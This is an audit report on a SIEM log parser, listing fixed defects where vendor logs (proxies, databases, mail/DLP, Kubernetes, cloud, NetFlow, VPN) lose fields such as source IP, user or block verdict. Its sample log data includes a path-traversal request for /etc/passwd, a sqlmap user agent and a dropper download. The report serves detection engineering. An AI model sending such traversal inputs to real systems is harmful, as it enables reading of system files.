# Parser audit findings — 12-family adversarial sweep

Run: 81 agents, 69 claims, **58 confirmed**, 11 refuted.
Every entry below was reproduced by an independent verifier against a realistic
vendor record; claims that rested on invented formats were refuted and are listed
at the end. Items are struck through as they ship.

## HIGH (34)

### [web-proxy] ~~Zscaler NSS web feed loses client IP, URL, threat name and status — the envelope branch shadows the branch that understands web records~~  **[FIXED]**

- **Impact:** Every Zscaler web-proxy event arrives with no source IP, no destination, no URL and no threat name. Malware-download blocks, C2 callouts, URL-category violations and threat-name pivots are all blind on what is typically the SIEM's primary web-egress telemetry. Any rule or hunt keyed on sourceIp, destinationIp or the requested URL matches nothing for this source.
- **Should be claimed by:** parseZscaler flat-record branch (server/logParsers.ts:3529), which already reads ClientIP/url/threatname/login correctly
- **Observed:** `parseLogLine -> {"parserUsed":"zscaler","source":"zscaler","level":"warn","category":"proxy","user":"jdoe@example.com","action":"block","message":"Blocked  : → : rule=","fields":{"userAgent":"sqlmap/1.7.2"}}  — no sourceIp, no destinationIp, no URL, no threatname, no status; message is a skeleton of empty separators. The SAME record without the NSS envelope parses correctly: {"parserUsed":"zscaler`

### [web-proxy] ~~Blue Coat ProxySG: HTTP status, method, URL path and query string are never read; denials whose filter column is not literally DENIED are emitted as action=allow, level=info~~  **[FIXED]**

- **Impact:** On the proxy source only the client IP survives. Every web-attack rule that matches SQLi/XSS/traversal in the query string, every status-code rule, and every 'which URL did this host fetch' hunt returns nothing for ProxySG. Additionally any deny whose sc-filter-result column is not literally DENIED/blocked (policy denies, malware-scan blocks, ICAP rejects) is recorded as an allowed, informational event — a block that looks like a success.
- **Observed:** `parseLogLine -> {"parserUsed":"bluecoat-proxysg","level":"info","category":"proxy","sourceIp":"203.0.113.44","port":80,"action":"allow","message":"[ProxySG] action=OBSERVED url= client=203.0.113.44"}  — no fields object at all, url= is empty, and a 403 TCP_DENIED malware download is level=info action=allow. With sc-filter-result=DENIED the same line gives action=block but STILL: {"message":"[Proxy`

### [web-proxy] ~~Envoy / Istio ingress access logs are emitted with no source IP at all~~  **[FIXED]**

- **Impact:** Every Envoy/Istio ingress event is actor-less. Per-source-IP brute force, scanner, credential-stuffing and rate rules, geo enrichment, and IP threat-intel matching are all dead for service-mesh ingress. A 403 UAEX (RBAC authorization denial) cannot be attributed to any client, so authorization-failure correlation cannot group by attacker.
- **Observed:** `parseLogLine -> {"parserUsed":"envoy","source":"envoy","level":"warn","category":"webserver","action":"block","protocol":"http","message":"POST /v1/admin 403","fields":{"httpStatus":403,"httpMethod":"POST","requestUrl":"/v1/admin"}}  — no sourceIp key. Same for the default 404 line: {"parserUsed":"envoy",...,"message":"GET /admin/../../etc/passwd 404"} with no sourceIp.`

### [web-proxy] ~~Squid: proxy denials carry action = the HTTP method, and a denied CONNECT normalizes to action "allow"~~  **[FIXED]**

- **Impact:** A blocked HTTPS CONNECT to a malicious or policy-denied host is recorded as an allowed action — a block that reads as a success. Any dashboard or rule filtering action=block on the proxy source misses every Squid denial, and action=allow counts denied egress as successful egress. The authenticated proxy user, the main pivot for 'who browsed to the malicious URL', is dropped too.
- **Observed:** `parseLogLine -> {"parserUsed":"squid","level":"warn","category":"proxy","sourceIp":"10.0.0.55","port":443,"action":"allow","protocol":"http","message":"CONNECT badsite.example.com:443 TCP_DENIED/407"}. A denied GET is indistinguishable from an allowed one: TCP_DENIED/403 GET http://malware.example.com/dropper.exe -> "action":"GET"; TCP_MISS/200 GET http://www.example.com/index.html -> "action":"GE`

### [database] ~~Elasticsearch audit JSON: real flat dotted-key shape produces a completely empty event (no user, no client IP, no action, level=info)~~  **[FIXED]**

- **Impact:** Elasticsearch's <cluster>_audit.json emits FLAT dotted keys ("event.action", "user.name", "origin.address") — that is the only shape the product writes. parseElasticsearchAudit (server/logParsers.ts:4589) admits the doc on obj["node.name"] but then reads NESTED paths in the emission (line 4642: `sourceIp: safeIp(obj.source?.ip || obj.origin?.address), user: safeUser(obj.user?.name)`; evtType from `obj.event?.type || obj.event?.action`). Every real ES audit record therefore normalizes to message "  " with no user, no source IP, no action and level=info. Brute-force/password-spray against Elasticsearch, access_denied, and access_granted on a PII index are all indistinguishable blanks — yet parserUsed="elasticsearch" so parser-health metrics report them as successfully parsed. Because dispatch is linear (parseElasticsearchAudit runs at parseJSON offset 76), the later parseElasticSecurity/parseElasticECS handlers (offsets 495/500) never get a chance.
- **Should be claimed by:** parseElasticsearchAudit, after it reads the flat dotted keys it is actually fed
- **Observed:** `{"parserUsed":"elasticsearch","source":"elasticsearch","level":"info","category":"database","message":"  "}

A/B control — the SAME event re-shaped with NESTED keys (event.type -> event:{type}, user.name -> user:{name}, origin.address -> origin:{address}) parses fine:
{"parserUsed":"elasticsearch","source":"elasticsearch","level":"info","category":"database","user":"elastic","message":"rest elasti`

### [database] ~~Oracle audit trail: STATUS / return code is never read — a failed SYSDBA logon (ORA-01017) is byte-identical to a successful one~~  **[FIXED]**

- **Impact:** parseOracleAudit (server/logParsers.ts:3783-3810) computes level solely from the ACTION verb (/DROP|ALTER|GRANT|REVOKE|DELETE/) and never references STATUS or RETURNCODE — grep for STATUS/RETURNCODE inside 3783-3811 returns nothing. Every failed Oracle audit record — failed SYSDBA logons, denied SELECTs on audited tables, failed GRANTs — is emitted as an info-level 'allow'. A password-spray campaign against SYS/SYSTEM is normalized to look exactly like normal successful connects, so any rule keyed on failure count, action=deny, or level>=warn sees nothing.
- **Should be claimed by:** parseOracleAudit, reading STATUS/RETURNCODE
- **Observed:** `A/B run where the ONLY difference between the two blocks is the STATUS value:
STATUS=0    -> {"parserUsed":"oracle","source":"oracle","level":"info","category":"database","user":"SYS","sourceIp":"203.0.113.55","action":"allow","message":"CONNECT"}
STATUS=1017 -> {"parserUsed":"oracle","source":"oracle","level":"info","category":"database","user":"SYS","sourceIp":"203.0.113.55","action":"allow","me`

### [database] ~~MySQL Enterprise Audit JSON: status read from the wrong key — a failed root login reports status=0/allow; query text, accessed table and client IP are all dropped~~  **[FIXED]**

- **Impact:** MySQL's audit_log_format=JSON nests the outcome and payload under `connection_data`, `general_data` and `table_access_data`, but parseMySQLAuditJson (server/logParsers.ts:48817) reads `obj.connection?.status || obj.general?.status` (line 48859) and never reads any *_data.query, *_data.table or login.ip. Consequences: (a) every failed MySQL login — including root brute force from an external IP — is emitted as level=info action=allow status=0, identical to a success, so failed-login-threshold rules never fire; (b) the SQL statement is discarded from the normalized event, so data-exfil (INTO OUTFILE) and SQL-injection content rules have nothing to match; (c) the accessed schema/table is discarded; (d) no client IP is set at all, so IP-based correlation and geo/threat-intel enrichment are dead for this source. rawLine is additionally overwritten with JSON.stringify(obj).substring(0,500), truncating longer statements even for raw-text searching.
- **Should be claimed by:** parseMySQLAuditJson, reading connection_data/general_data/table_access_data and login.ip
- **Observed:** `real (connection_data.status=1045, i.e. ER_ACCESS_DENIED)
  -> {"parserUsed":"mysql-audit-json","source":"mysql","level":"info","category":"database","user":"root","action":"allow","message":"[MySQL Audit] class=connection event=connect user=root@203.0.113.55 status=0"}
successful connect (connection_data.status=0)
  -> {"parserUsed":"mysql-audit-json",...,"user":"appuser","action":"allow","messag`

### [mail-dlp] ~~Microsoft 365 DLP rule matches (DlpRuleMatch) are hijacked by the CrowdStrike/Defender EDR parser on a bare `IncidentId` key — policy name, sender, recipients, block action and severity are all dropped~~  **[FIXED]**

- **Impact:** Every Microsoft Purview / Exchange Online DLP rule match is stored as a level-info "edr" event with no user, no action, no policy name and no recipients. Rules that key on DLP policy name, on the outbound recipient domain, or on action=BlockAccess match nothing; the insider who mailed 12 SSNs to two external mailboxes is never attributed (user is undefined, and even the fallback path attributes it to the literal string "DlpAgent", not to insider@contoso.com). The `|| obj.IncidentId` clause at server/logParsers.ts:2728 is the broad gate — parseEDRJson is 5th in the parseJSON chain (defined at :2697) so it wins over parseOffice365 (:3673) and parseMicrosoftPurview (:48016).
- **Should be claimed by:** parseMicrosoftPurview (server/logParsers.ts:48016) — after fixing its gate to read PolicyDetails[].PolicyName
- **Observed:** `parseLogLine → {"p":"defender","source":"defender","lvl":"info","cat":"edr","iocs":["email:cy4pr12mb998877@namprd12.prod.outlook"],"ts":"2026-07-30T14:22:11.000Z","msg":"{\"CreationTime\":\"2026-07-30T14:22:11\",\"Id\":\"a1b2c3d4-..."} — user, action, sourceIp all undefined; message is a raw JSON dump. Control run with the SAME record and only `IncidentId` deleted proves the shadowing: {"p":"offic`

### [mail-dlp] ~~Exchange message-tracking logs: the `user`/sender field is filled with the RFC-5322 Message-ID on DELIVER/FAIL rows and with the RECIPIENT on RECEIVE rows; the multi-recipient list is never extracted~~  **[FIXED]**

- **Impact:** Two independent bugs on the same log family. (1) parseMessageTraceCSV (defined :3756, dispatched at :91359) claims DELIVER/FAIL rows before parseExchange (defined :5587, dispatched at :91657) because its dispatch guard only needs an '@', >=6 commas and the substring /Deliver|Fail|.../; its column heuristic then takes the FIRST field containing '@', which is column 11 (message-id), so the user pivot is a Message-ID string and the real sender is never stored. (2) parseExchange's recipient regex is /\{([\w.+%-]+@[\w.-]+)\}/ — it looks for recipients inside curly braces, which Exchange message tracking never emits (it uses a quoted semicolon-separated recipient-address column), so `to=?` on every row and no recipient field at all; and its sender regex /,([\w.+%-]+@[\w.-]+),/ takes the first bare comma-delimited email, which on a single-recipient RECEIVE row is the recipient. Any exfil/BEC rule keyed on "internal user sent mail to external domain" is blind: the sender is wrong or a Message-ID, and the recipient list is absent.
- **Should be claimed by:** parseExchange (server/logParsers.ts:5587), with column-indexed extraction of sender-address (col 20) and recipient-address (col 13, ';'-split)
- **Observed:** `DELIVER row → {"p":"messagetrace-csv","lvl":"info","user":"<CY4PR12MB1234@namprd12.prod.outlook.com>","msg":"[DELIVER] from: <CY4PR12MB1234@namprd12.prod.outlook.com> to: partner@external-vendor.com;finance@contoso.com"}. FAIL row (same layout, event-id FAIL, sender attacker@evil.zz) → {"p":"messagetrace-csv","lvl":"error","user":"<9911@evil.zz>"}. RECEIVE row (reaches parseExchange) → {"p":"excha`

### [mail-dlp] ~~Mimecast: `status` is never read when `route` is present, so a policy-held or rejected message is byte-identical to a delivered one — and `heldReason` (the DLP policy) is dropped~~  **[FIXED]**

- **Impact:** server/logParsers.ts:4845 computes level as /reject|held|bounce|block/i.test(obj.route || obj.status || "") and :4847 builds the message from `obj.route || obj.status` — because Mimecast always populates `route` (inbound/outbound), `status` is short-circuited away on every real record. An outbound message held by a Mimecast DLP content-examination policy is indexed as a level-info delivered email with no action field and no trace of the word "held" anywhere, so it sinks below the warn floor that alerting gates on and cannot be distinguished from normal mail flow by any rule. The dedicated parseMimecastJson (:53919), which does set level warn and action deny, is dispatched ~2070 entries later and is unreachable for any record parseMimecast claims.
- **Should be claimed by:** parseMimecast, fixed to test route AND status independently
- **Observed:** `status:"held"      → {"p":"mimecast","lvl":"info","cat":"email","user":"finance@contoso.com","msg":"outbound finance@contoso.com → partner@external-vendor.com subj: \"Customer list export Q3\""} (no `action` key at all)
status:"rejected"  → IDENTICAL output: {"p":"mimecast","lvl":"info",...,"msg":"outbound finance@contoso.com → partner@external-vendor.com subj: ..."}
status:"delivered" → IDENTICAL`

### [mail-dlp] ~~Proofpoint TAP: malwareScore is never read, so a message TAP blocked as MALWARE is leveled `info`; recipients[] is truncated to element 0 and the attachment filename/SHA256 and threat classification are discarded~~  **[FIXED]**

- **Impact:** server/logParsers.ts:3800 sets level from `(obj.spamScore||0) > 50 || (obj.phishScore||0) > 50` — malwareScore and impostorScore are never consulted, so every malware/impostor detection whose spam and phish scores are low (spam=4, phish=46 here) is filed at level info, below the warn floor alerting keys on. :3804 does `user: safeUser(obj.recipient?.[0])`, silently discarding recipients 2..N — the other two targeted users are invisible to any per-user detection, watchlist match or blast-radius query. The attachment SHA256 (the single most pivotable IOC in a TAP record) and the MALWARE classification never leave the parser.
- **Should be claimed by:** parseProofpoint, extended to read malwareScore/impostorScore, threatsInfoMap[].classification, messageParts[].sha256 and the full recipient[] array
- **Observed:** `parseLogLine → {"p":"proofpoint","lvl":"info","cat":"email","user":"clark@pharmtech.zz","sip":"192.0.2.255","ts":"2026-07-30T21:18:38.000Z","msg":"Please find a totally safe invoice attached. from e99d7ed5580193f36a51f597bc2c0210@evil.zz spam=4 phish=46"} — no `action`, no iocs for the attachment hash, and only 1 of the 3 recipients.`

### [container-k8s] ~~k8s audit: objectRef.subresource is dropped — `kubectl exec` / port-forward / SA token-request normalize identically to an ordinary pod create~~  **[FIXED]**

- **Impact:** Every interactive shell into a production pod, every port-forward tunnel to an internal service, and every ServiceAccount token mint is stored as an indistinguishable `create pods` / `create serviceaccounts` event with level=info and action=allow. No detection rule keying on exec/attach/portforward/token can fire, and an analyst reading the message cannot tell an operator shelling into payments apart from the deployment controller creating a pod.
- **Observed:** `parseLogLine -> {"source":"k8s-audit","level":"info","category":"kubernetes","message":"create pods/payments-0 by system:serviceaccount:dev:ci-deployer code=101","sourceIp":"10.42.11.4","user":"system:serviceaccount:dev:ci-deployer","action":"allow","parserUsed":"k8s-audit"} (no `fields`). The control event -- a plain `create pods` with NO subresource -- normalizes to the byte-identical message "c`

### [container-k8s] ~~k8s audit: objectRef.namespace is dropped entirely; the namespace-aware parseKubeAuditJson is structurally unreachable behind parseK8sAudit~~  **[FIXED]**

- **Impact:** Namespace is the primary blast-radius and scoping dimension in Kubernetes. `list secrets` in kube-system (cluster-takeover) and `list secrets` in a sandbox namespace (routine) are stored as the same event. Any rule of the form 'secrets read outside namespace X', 'anything in kube-system', or per-namespace baselining has no field to key on, and the richer parser that would have supplied it is dead code.
- **Should be claimed by:** parseKubeAuditJson (defined 36016, dispatched 56294) — emits ns= and untruncated rawLine
- **Observed:** `kube-system variant -> {"source":"k8s-audit","message":"list secrets/ by system:serviceaccount:default:build-runner code=200","sourceIp":"10.42.3.88","user":"system:serviceaccount:default:build-runner","action":"allow","parserUsed":"k8s-audit"}. The identical request against namespace `sandbox` produces a byte-identical normalized record (same message, same everything). Note the literal `secrets/``

### [container-k8s] ~~k8s audit: impersonatedUser is never surfaced, and the generic extractor writes the literal character `{` into fields.targetUser~~  **[FIXED]**

- **Impact:** `kubectl --as` impersonation is the standard k8s privilege-escalation primitive (a user with `impersonate` verb assuming a system:masters ServiceAccount). The stored event attributes the action solely to the low-privilege impersonator, so a rule watching for privileged-identity activity sees nothing. Worse, fields.targetUser -- the exact field a rule would key on -- is populated with garbage rather than left empty, so a `targetUser exists` predicate matches with a meaningless value.
- **Observed:** `parseLogLine -> {"source":"k8s-audit","level":"info","message":"list secrets/ by dev@corp.example code=200","sourceIp":"10.42.9.5","user":"dev@corp.example","action":"allow","parserUsed":"k8s-audit","fields":{"targetUser":"{"}}. The effective identity -- `system:serviceaccount:kube-system:clusterrole-aggregation-controller` carrying `system:masters` -- appears in no field. The only trace is fields`

### [cloud-aws] ~~GuardDuty EKS/Kubernetes findings lose the actor, the source IP and the cluster entirely~~  **[FIXED]**

- **Impact:** A severity-8 "exec into a kube-system pod by an unauthenticated principal" alert lands with no actor, no source IP and no cluster identity — only prose. The command executed (/bin/sh) and the exec requestUri are also dropped. sourceIp-grouped threshold rules (e.g. cloudDetectionRules cloud-aws-019 pattern, any brute-force/aggregation rule) cannot group these events at all, UEBA gets no principal, and the affected cluster cannot be pivoted on. This affects the whole GuardDuty EKS Protection family (Execution:Kubernetes/*, Persistence:Kubernetes/*, Discovery:Kubernetes/*, CredentialAccess:Kubernetes/*).
- **Observed:** `parser=guardduty source=guardduty level=error cat=cloud_threat
    user=undefined srcIp=undefined dstIp=undefined port=undefined action="KUBERNETES_API_CALL" host=undefined iocs=undefined
    msg="Kubernetes API exec was invoked on a pod within kube-system namespace in EKS Cluster prod-cluster. — A Kubernetes API commonly used to execute a command inside a container was invoked on a pod inside the`

### [cloud-aws] ~~Cross-account AssumeRole normalizes to "by unknown" — the calling account, the principalId and the assumed role are all dropped~~  **[FIXED]**

- **Impact:** cloudDetectionRules.ts cloud-aws-023 "AWS IAM Role Assumed by External Account" is a CRITICAL-severity rule that matches on message contains "AssumeRole" + source contains "sts.amazonaws.com" — so it fires correctly, but the resulting alert identifies neither the external account that assumed the role nor which role was assumed. The two facts the rule exists to surface are both missing from the normalized event, so triage requires manually re-reading rawLine for every hit. Entity-based correlation, UEBA baselining and watchlist matching on the calling principal are impossible.
- **Observed:** `parser=cloudtrail source=sts.amazonaws.com level=info cat=authentication
    user=undefined srcIp="203.0.113.99" action="AssumeRole" host="123456789012"
    msg="AssumeRole by unknown "

Neither the calling account 999988887777, nor principalId AROAEXAMPLEID:ops-session, nor the target roleArn OrganizationAccountAccessRole appears anywhere. `hostname` is set to recipientAccountId (123456789012) — `

### [cloud-gcp-oci] ~~Oracle OCI audit events are claimed by parseTraceeB167Json and emitted completely empty~~  **[FIXED]**

- **Impact:** The ENTIRE Oracle OCI Audit stream is destroyed at parse time, not merely degraded. Every OCI event lands as source="Tracee", category="security", level="info", empty message, no user, no sourceIp, no action, and no eventType. A denied bucket delete on the audit-archive bucket (401 NotAuthenticated) is byte-for-byte identical to a successful CreateUser. Nothing keys on it: no principal to correlate, no caller IP to enrich or geo-check, no method name to match, and an empty message so every message-substring rule is inert. It also poisons the Tracee runtime-security source with thousands of blank events.
- **Should be claimed by:** parseOCIAuditJson (server/logParsers.ts:49649, dispatch :57536)
- **Observed:** `parseLogLine returns:
=== oci-delete-401
{"parser":"parseTraceeB167Json","source":"Tracee","level":"info","category":"security","message":""}

The success variant (com.oraclecloud.identityControlPlane.CreateUser, response.status 200) returns the IDENTICAL object:
=== oci-createuser-ok
{"parser":"parseTraceeB167Json","source":"Tracee","level":"info","category":"security","message":""}

A/B isolatio`

### [cloud-gcp-oci] ~~GCP Cloud Armor DENY is indistinguishable from ALLOW — parseGCPAuditLog claims LB request logs on bare logName~~  **[FIXED]**

- **Impact:** The entire Cloud Armor / external HTTPS load-balancer stream loses its verdict and its attacker IP. Every WAF block and every allowed request normalize to message="requests" with sourceIp undefined and action undefined, so no rule can match on deny/block, no brute-force or scanner correlation can group by client IP, no threat-intel enrichment fires on 203.0.113.77, and the requested URL and offending policy are gone. This is the same failure class already confirmed in Azure AD sign-ins: a blocked attack renders identically to normal traffic.
- **Should be claimed by:** parseGCPCloudArmorJson (server/logParsers.ts:48829, dispatch :57384)
- **Observed:** `=== gcp-cloudarmor-DENY
{"parser":"gcp","source":"gcp","level":"warn","category":"cloud","message":"requests"}
=== gcp-cloudarmor-ALLOW
{"parser":"gcp","source":"gcp","level":"info","category":"cloud","message":"requests"}

Both carry NO sourceIp, NO action, NO url, NO policy name — the whole message is the string "requests" (the last path segment of logName). The only difference between a sqlmap `

### [netflow-ids] ~~nfdump default text export never reaches parseNetFlow — dispatch gate requires the protocol token AFTER the arrow, but nfdump emits it BEFORE~~  **[FIXED]**

- **Impact:** The dispatch gate at logParsers.ts:91352 is /^\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}.*\s+\S+\s*->\s*\S+.*\b(TCP|UDP|ICMP|GRE|ESP)\b/ — it demands a proto token to the RIGHT of the '->'. nfdump's default `-o line` output puts Proto to the LEFT (Date, Duration, Proto, Src:Port -> Dst:Port, Packets, Bytes, Flows), so branch 1 of parseNetFlow is dead code and the whole line falls through the entire text chain to the raw fallback. Every NetFlow v5/v9/IPFIX text export ingested this way is stored with category "raw", source "unknown", and NO destination IP, NO destination port, NO protocol, NO packets/bytes. sourceIp is only populated by the generic first-IP-in-line sweep, so there is not even a guaranteed direction. Any rule keying on destinationIp/port/protocol over flow data (egress to rare port, SMB lateral movement, C2 destination pivots) sees nothing.
- **Should be claimed by:** parseNetFlow (logParsers.ts:3923), branch 1
- **Observed:** `parseLogLine -> {"parserUsed":"raw","source":"unknown","level":"info","category":"raw","message":"2026-06-02 22:00:00.123     0.512 TCP       10.4.2.15:49234 ->    203.0.113.77:445        14     2100     1","sourceIp":"10.4.2.15","timestamp":"2026-06-02T22:00:00.123Z"}  (UDP variant identical: parserUsed "raw"). No destinationIp, no port, no protocol.

Control, same data with proto moved after the`

### [netflow-ids] ~~Azure NSG flow logs are claimed by parseAzureLog before parseAzureNSGFlowJson — full 5-tuple and the ALLOW/DENY decision are discarded; a denied inbound RDP is byte-identical to an allowed HTTPS flow~~  **[FIXED]**

- **Impact:** parseAzureLog (logParsers.ts:2468) is dispatched at logParsers.ts:54423; parseAzureNSGFlowJson (logParsers.ts:36758) is dispatched 1900+ lines later at logParsers.ts:56360. parseAzureLog's gate at logParsers.ts:2473-2474 accepts any object whose resourceId matches /^\/subscriptions\/[\w-]+/i (case-insensitive, so Azure's uppercase /SUBSCRIPTIONS/ matches), and every NSG flow-log record carries exactly that resourceId. The specialist that decodes properties.flows[].flows[].flowTuples[] therefore NEVER runs. Result: the entire 5-tuple, the NSG rule name, and the trafficDecision (A/D) field are dropped. Denied inbound RDP/SMB from the internet — the primary reason NSG flow logs are collected — is stored as an info-level event indistinguishable from any allowed flow. This is the exact same defect shape as the already-confirmed SignInLogs case; parseAzureLog already contains a hand-off for _AAD_SIGNIN_CATEGORIES (logParsers.ts:2506) and needs the same for category === "NetworkSecurityGroupFlowEvent".
- **Should be claimed by:** parseAzureNSGFlowJson (logParsers.ts:36758, dispatched logParsers.ts:56360)
- **Observed:** `DENY record -> {"parserUsed":"azure","source":"azure","level":"info","category":"NetworkSecurityGroupFlowEvent","message":"NetworkSecurityGroupFlowEvents","action":"NetworkSecurityGroupFlowEvents","hostname":"NSG-WEB"}  — sourceIp, destinationIp, port, protocol all absent.

Same record with rule UserRule_AllowWebIn and tuple "1780437600,198.51.100.9,10.4.2.15,40000,443,T,I,A,B,,,," (an ALLOW) -> {`

### [netflow-ids] ~~parseNetflowB169Json claims any JSON with a nested "netflow" key but only reads FLAT top-level fields — Logstash/Elastic NetFlow codec output is stored as a completely empty network event~~  **[FIXED]**

- **Impact:** parseNetflowB169Json (logParsers.ts:24234) gates on `if (!obj.netflow && obj.source !== 'netflow' && !obj.flow_records) return null;` (logParsers.ts:24237) — the presence of the nested `netflow` object is enough to claim. Its emission block then reads only flat top-level keys (obj.src_ip || obj.source_ip, obj.dst_ip || obj.dest_ip) and never touches netflow.ipv4_src_addr / ipv4_dst_addr / l4_dst_port / protocol, and emits no port or protocol field at all. Nested `netflow.*` is precisely the shape the Logstash netflow codec and the Elastic Filebeat netflow module produce, i.e. one of the most common NetFlow v5/v9 JSON delivery paths. Every such flow lands as an empty-message, IP-less, port-less, protocol-less row. It is strictly worse than not claiming: parseNetflowJson (logParsers.ts:53313) already declined at logParsers.ts:54813 because there is no top-level src_addr, and the generic JSON fallback would at least have put the whole flow payload into `message` where a regex rule could hit it — parseNetflowB169Json truncates it to "". Beaconing, egress-volume, and lateral-SMB rules are blind on this source.
- **Should be claimed by:** a parser that reads the nested netflow.* fields; parseNetflowJson (logParsers.ts:53313) is the closest existing one but only understands flat src_addr/dst_addr
- **Observed:** `v9 -> {"parserUsed":"parseNetflowB169Json","source":"NetFlow","level":"info","category":"network","message":"","hostname":"10.1.1.1"}  — message is the empty string; sourceIp, destinationIp, port, protocol, action all absent.

v5 record ({"netflow":{"version":5,...,"ipv4_src_addr":"203.0.113.77","ipv4_dst_addr":"10.4.2.15","l4_src_port":54321,"l4_dst_port":3389,"in_pkts":9000,"in_bytes":540000,"pr`

### [netflow-ids] ~~Corelight/Zeek notice.log: the notice name (`note`) and description (`msg`) never reach the message, and `actions[0]` shadows `note` in `action` — every notice normalizes to the same string~~  **[FIXED]**

- **Impact:** parseCorelight's message template (logParsers.ts:52614) interpolates only _path, src, dst, proto and service — it never references obj.note or obj.msg. The action fallback chain at logParsers.ts:52618-52621 is `conn_state || actions[0] || note`, and Zeek populates actions[] with the constant Notice::ACTION_LOG on essentially every notice, so `note` is unreachable in practice (proven by the control run where deleting `actions` makes note appear). notice.log IS the alert-bearing Zeek/Corelight log type: Intel::Notice, Scan::Port_Scan, SSL::Invalid_Server_Cert, TeamCymruMalwareHashRegistry::Match, Traceroute::Detected. Every one of them now produces the same message text and the same action value, so no detection rule, dedup key, or triage query can tell them apart, and `msg` — which carries the actual intel indicator that hit — is discarded entirely.
- **Should be claimed by:** parseCorelight, but its message/action must include `note` and `msg` for _path === "notice"
- **Observed:** `Scan::Port_Scan -> {"parserUsed":"corelight","source":"corelight","level":"warn","category":"network_detection","message":"[notice] 203.0.113.77 -> 10.4.2.15 proto=tcp ","sourceIp":"203.0.113.77","destinationIp":"10.4.2.15","port":445,"protocol":"tcp","action":"Notice::ACTION_LOG"}

Same record with note "SSL::Invalid_Server_Cert" and msg "SSL certificate validation failed with (self signed certif`

### [netflow-ids] ~~Darktrace model breach name is read from the wrong path (`threat.name`) — the real API puts it at `model.then.name`, so every model breach reads "anomaly"~~  **[FIXED]**

- **Impact:** logParsers.ts:52023 reads `obj.threat?.name || obj.model_name || "anomaly"`. Darktrace's /modelbreaches API carries the model under `model.then` / `model.now`, not `threat` and not `model_name`, so the fallback literal "anomaly" is emitted for every breach. The Darktrace model name IS the detection identity — it is what the analyst triages on and what any correlation/suppression rule keys on. Collapsing "Compromise / Beaconing to Rare Endpoint" and "Device / Anomalous SMB Session" (and every other model) into one indistinguishable string means Darktrace contributes a score and a device and nothing else. The breach's destination is also never emitted (destinationIp absent).
- **Should be claimed by:** parseDarktrace, reading model.then.name / model.now.name
- **Observed:** `"Compromise / Beaconing to Rare Endpoint" -> {"parserUsed":"darktrace","source":"darktrace","level":"error","category":"ndr","message":"[Score 0.92] anomaly — device wks-042","sourceIp":"10.4.2.15","hostname":"wks-042"}

Same shape with model.then.name = "Device / Anomalous SMB Session" -> {"message":"[Score 0.92] anomaly — device wks-042"} — IDENTICAL.

Control with the synthetic shape the parser`

### [vpn-network] ~~OpenVPN credential-failure lines fall through to the raw fallback — no vpn category, no action, no user~~  **[FIXED]**

- **Impact:** This is OpenVPN's canonical native log format (`--log` file / stdout: 'Day Mon DD HH:MM:SS YYYY <peer> <message>'), and 'TLS Auth Error: Auth Username/Password verification failed for peer' is THE line a wrong-password/brute-force attempt emits. Both gates miss it: the dispatch gate (server/logParsers.ts:91397-91404) accepts only openvpn/ovpn-, 'TLS: Initial packet from', 'MULTI:', 'VERIFY OK|ERROR ... CN=', 'AUTH_FAILED'; parseOpenVPN's own gate (4366-4372) is the same set. Yet parseOpenVPN's isFailed regex at line 4373 explicitly contains `TLS (?:Auth )?Error` — dead code it can never see. Result: OpenVPN password-spray/brute-force lands in category="raw" with action=undefined, so any rule keyed on category=vpn or action=auth_failed counts zero, and per-source failure thresholds never fire.
- **Should be claimed by:** openvpn (parseOpenVPN, server/logParsers.ts:4361)
- **Observed:** `OVPN-untagged-authfail     {"p":"raw","cat":"raw","lvl":"error","src":"198.51.100.77","msg":"Tue May 14 09:10:41 2024 198.51.100.77:51234 TLS Auth Error: Auth Username/Passw"}
OVPN-untagged-authfail2    {"p":"raw","cat":"raw","lvl":"error","src":"198.51.100.77","msg":"Tue May 14 09:10:42 2024 198.51.100.77:51235 TLS Error: TLS handshake failed"}
Positive control, same event with the syslog program`

### [vpn-network] ~~Pulse Connect Secure / Ivanti: username dropped on every native-format line, including auth failures~~  **[FIXED]**

- **Impact:** parsePulseSecure (server/logParsers.ts:4993) reads the user only from key=value pairs — `user: safeUser(kv.primaryUsername || kv.user)` at line 5008 — but the native Ivanti Connect Secure / Pulse `ive` syslog format contains no `=` at all, so kv is empty and user is always undefined. Every Ivanti VPN auth failure, session start and session end arrives with no user attribution. Password spray, impossible-travel, and per-user VPN-anomaly detection on the single most-exploited VPN appliance family are all blind. Everything else on the line (IP, action, category) is extracted correctly, so the event looks healthy in the UI while the actor is missing.
- **Observed:** `PCS-auth-failed            {"p":"pulse-secure","cat":"vpn","lvl":"warn","src":"198.51.100.77","act":"block","msg":"..."}   <- no `user` key at all
PCS-session-started        {"p":"pulse-secure","cat":"vpn","lvl":"info","src":"203.0.113.45","act":"allow",...}   <- no `user`
PCS-pri-auth-failed (with <134> PRI header) — same, no `user`
Positive control with the KV form:
PCS-kv-control             {"`

### [vpn-network] ~~Cisco NX-OS config-change event loses the actor (who changed the switch config)~~  **[FIXED]**

- **Impact:** The only actor-extraction pattern for config changes is `\bby\s+([\w.@\\-]+)\s+on\s+(?:console|vty|tty)` (server/logParsers.ts:1816), which requires the literal token console/vty/tty immediately after 'on'. IOS writes 'on vty0' and matches; NX-OS writes 'on <ip>@pts/N' and does not. Unauthorized-config-change detection on the entire Nexus datacenter switching fleet records the change with no username, so 'config changed by a non-approved admin' and per-admin change-rate rules cannot fire. Same regex shape means IOS-XR/other 'by <user> on <tty-path>' variants are affected too.
- **Observed:** `NXOS-vshd-control          {"p":"cisco","cat":"network","lvl":"warn","src":"10.1.1.50","msg":"Configured from vty by admin on 10.1.1.50@pts/0"}   <- no `user`
Positive control, the IOS wording:
IOS-config-control         {"p":"cisco","cat":"network","lvl":"warn","src":"10.1.1.50","user":"netadmin","msg":"Configured from console by netadmin on vty0 (10.1.1.50)"}`

### [vpn-network] ~~Network-gear AAA authentication failures lose the attempted username (pam_aaa / PAM shapes)~~  **[FIXED]**

- **Impact:** parseCiscoSyslog has no `for user <x>` pattern (server/logParsers.ts:1813-1816), and parseCiscoNXOS (5742) — which is unreachable behind it anyway (dispatch offset 264 vs 839) — never extracts a user either. So management-plane brute force against switches and routers is recorded with an IP but no target account: you cannot distinguish credential stuffing against `admin` from a single user fat-fingering a password, and 'attempts against a privileged account' rules never match. The second line additionally misses category=authentication because facility DAEMON / mnemonic SYSTEM_MSG do not hit the auth heuristic at line 1801, so it will not even appear in an authentication-scoped search.
